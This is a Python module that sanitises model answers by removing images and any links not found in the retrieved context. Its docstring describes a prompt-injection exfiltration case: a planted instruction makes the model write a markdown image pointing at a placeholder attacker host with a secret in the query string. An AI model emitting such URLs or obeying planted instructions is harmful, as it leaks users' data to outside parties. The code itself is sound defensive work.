"""Remove images and unsupported URLs from an answer (audit phase 5, F8; D-102).

A planted instruction can make the model write ``![x](https://attacker/log?d=<secret>)``: a
client that renders markdown fetches the image with no click, so the URL carries data out.
Images are always removed. A link or bare URL is kept only when the same URL appears in the
context the answer was written from, because then it carries nothing the documents did not
already say. Citation markers (``[[chunk:<id>]]``) are never touched.
"""

import re
from collections.abc import Callable
from dataclasses import dataclass

LINK_REMOVED = "[link removed]"

_IMAGE_INLINE = re.compile(r"!\[[^\]\n]*\]\([^)\n]*\)")
_IMAGE_REFERENCE = re.compile(r"!\[[^\]\n]*\]\[[^\]\n]*\]")
_HTML_IMAGE = re.compile(r"<\s*img\b[^>]*>?", re.IGNORECASE)
# ``[ref]: https://...`` definitions turn ``[text][ref]`` (and ``![x][ref]``) into live URLs.
_REFERENCE_DEFINITION = re.compile(r"(?m)^[ \t]{0,3}\[[^\[\]\n]+\]:[ \t]*\S+")
_INLINE_LINK = re.compile(
    r"(?<!!)\[(?P<text>[^\[\]\n]*)\]\(\s*<?(?P<url>[^)\s>]*)>?(?:\s+[\"'(][^)\n]*)?\)"
)
_AUTOLINK = re.compile(r"<(?P<url>[a-z][a-z0-9+.-]*:[^>\s]+)>", re.IGNORECASE)
_BARE_URL = re.compile(r"(?:\b[a-z][a-z0-9+.-]*://|\bwww\.)[^\s<>()\[\]]+", re.IGNORECASE)
_TRAILING_PUNCTUATION = ".,;:!?'\""


@dataclass(frozen=True)
class LinkResult:
    """The cleaned text and how many images and URLs were removed (no URLs are kept here)."""

    text: str
    removed: int


def strip_unsupported_links(answer: str, context_text: str) -> LinkResult:
    """Remove every image, and every link or URL that does not appear in ``context_text``.

    Args:
        answer: The model's answer, citation markers included.
        context_text: The text of the context chunks, joined.

    Returns:
        The answer with images deleted, unsupported markdown links reduced to their text and
        unsupported bare URLs replaced by ``[link removed]``, and the number of removals.
    """
    removed = 0

    def drop(_: re.Match[str]) -> str:
        nonlocal removed
        removed += 1
        return ""

    text = _IMAGE_INLINE.sub(drop, answer)
    text = _IMAGE_REFERENCE.sub(drop, text)
    text = _HTML_IMAGE.sub(drop, text)
    text = _REFERENCE_DEFINITION.sub(drop, text)

    def link(match: re.Match[str]) -> str:
        nonlocal removed
        if match.group("url") and match.group("url") in context_text:
            return match.group(0)
        removed += 1
        return match.group("text")

    def autolink(match: re.Match[str]) -> str:
        nonlocal removed
        if match.group("url") in context_text:
            return match.group(0)
        removed += 1
        return LINK_REMOVED

    def bare(match: re.Match[str]) -> str:
        nonlocal removed
        url = match.group(0).rstrip(_TRAILING_PUNCTUATION)
        tail = match.group(0)[len(url) :]
        if url in context_text:
            return match.group(0)
        removed += 1
        return LINK_REMOVED + tail

    text = _INLINE_LINK.sub(link, text)
    text = _AUTOLINK.sub(autolink, text)
    text = _bare_urls_outside_links(text, bare)
    return LinkResult(text=text, removed=removed)


def _bare_urls_outside_links(text: str, replace: Callable[[re.Match[str]], str]) -> str:
    """Apply ``replace`` to bare URLs that are not already inside a kept link or autolink."""
    kept = [m.span() for m in (*_INLINE_LINK.finditer(text), *_AUTOLINK.finditer(text))]
    out: list[str] = []
    last = 0
    for match in _BARE_URL.finditer(text):
        start, end = match.span()
        if any(a <= start and end <= b for a, b in kept):
            continue
        out.append(text[last:start])
        out.append(replace(match))
        last = end
    out.append(text[last:])
    return "".join(out)
